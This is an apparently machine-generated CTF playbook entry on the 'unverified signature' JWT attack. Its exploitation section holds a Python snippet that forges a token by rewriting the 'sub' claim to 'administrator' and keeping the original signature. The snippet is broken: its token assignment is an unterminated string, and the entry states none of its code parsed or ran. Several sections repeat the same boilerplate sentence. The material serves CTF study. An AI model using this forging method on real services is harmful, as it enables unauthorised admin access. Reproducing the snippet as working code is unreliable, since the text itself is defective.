# CTF Web - JWT & JWE Token Attacks - Unverified Signature (Crypto-Cat)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0C96369BD3228C1D`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-jwt.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-jwt.md#unverified-signature-crypto-cat
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** CTF Skills
**Difficulty:** 

## Description

Server decodes JWT without verifying the signature. Modify payload claims and re-encode with the original (unchecked) signature:

## Concept

Apply the documented Unverified Signature (Crypto-Cat) technique when a challenge shows the same pattern.

## Objective

Apply the documented Unverified Signature (Crypto-Cat) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 0/1 snippets parsed; none executed.

## Indicators

- Server decodes JWT without verifying the signature. Modify payload claims and re-encode with the original (unchecked) signature:
- Unverified Signature (Crypto-Cat)

## Tools

python

## Phases

### analysis: Recognize Unverified Signature (Crypto-Cat)

Server decodes JWT without verifying the signature. Modify payload claims and re-encode with the original (unchecked) signature:

### exploitation: Unverified Signature (Crypto-Cat)

Apply the documented unverified signature (crypto-cat) technique with challenge-specific parameters and inspect the result.

```python
import jwt, base64, json

token = "
parts = token.split('.')
payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))
payload['sub'] = 'administrator'
new_payload = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b'=').decode()
forged = f"{parts[0]}.{new_payload}.{parts[2]}"
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-jwt.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-jwt.md#unverified-signature-crypto-cat

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
